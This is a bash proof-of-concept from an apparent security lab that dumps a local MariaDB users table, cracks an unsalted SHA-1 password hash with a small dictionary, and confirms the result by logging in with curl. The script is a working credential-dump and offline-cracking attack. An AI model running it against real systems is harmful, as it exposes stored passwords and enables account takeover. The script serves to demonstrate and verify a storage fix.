#!/usr/bin/env bash
# PoC — Insecure password storage (unsalted SHA-1)
# Succeeds on the vulnerable edition, fails on the secure edition (Argon2id).
# Read-only against an AUTHORIZED local DB copy. No restore needed.
#
# Threat model: an attacker who obtains a dump of the users table (e.g. via a
# leak) cracks the fast, unsalted SHA-1 digests offline with a tiny dictionary.
set -u
BASE_URL="${BASE_URL:-http://127.0.0.1:5000}"
PROJECT="${COMPOSE_PROJECT:-student-auctions-initial}"
TARGET_USER="${HASH_USER:-giorgos}"
# Small offline candidate list (documented, bounded PoC).
CANDIDATES=("password" "123456" "letmein" "Student123!" "admin123" "qwerty")

sha1_of() { printf '%s' "$1" | shasum -a 1 | awk '{print $1}'; }

echo "== PoC Insecure Password Storage (unsalted SHA-1) =="

echo "[1] Dumping users.password_hash from the local lab DB ..."
dump="$(docker compose -p "$PROJECT" exec -T db sh -ec \
  'export MYSQL_PWD="$MARIADB_PASSWORD"; exec mariadb --skip-column-names --batch \
   --user="$MARIADB_USER" --database="$MARIADB_DATABASE" \
   --execute="SELECT username,password_hash FROM users;"' 2>/dev/null)"
if [ -z "$dump" ]; then
  echo "SETUP ERROR: could not read the DB (is project '$PROJECT' running?)."
  exit 2
fi
echo "$dump" | sed 's/^/    /'

STORED="$(echo "$dump" | awk -v u="$TARGET_USER" '$1==u{print $2}')"
echo "[2] Target '$TARGET_USER' stored hash: $STORED"

# Argon2id/bcrypt digests are not 40-hex SHA-1 strings -> the attack cannot run.
if ! printf '%s' "$STORED" | grep -Eq '^[0-9a-f]{40}$'; then
  echo "RESULT: NOT VULNERABLE — stored hash is not unsalted SHA-1 (secure edition)."
  echo "        A bounded offline SHA-1 dictionary cannot recover the password."
  exit 1
fi

echo "[3] Trying ${#CANDIDATES[@]} candidate passwords offline ..."
CRACKED=""
for c in "${CANDIDATES[@]}"; do
  if [ "$(sha1_of "$c")" = "$STORED" ]; then CRACKED="$c"; break; fi
done

if [ -z "$CRACKED" ]; then
  echo "RESULT: password not in this small dictionary (expand the list to crack)."
  exit 1
fi
echo "    CRACKED: '$TARGET_USER' password = '$CRACKED'  (SHA1 matches stored digest)"

echo "[4] Confirming the cracked password logs in ..."
code="$(curl -s -o /dev/null -w '%{http_code}' -L "$BASE_URL/login" \
  --data "username=$TARGET_USER&password=$CRACKED")"
echo "    login flow HTTP $code (302/200 = accepted)"
echo "RESULT: VULNERABLE — unsalted SHA-1 let a tiny offline dictionary recover the password."
exit 0
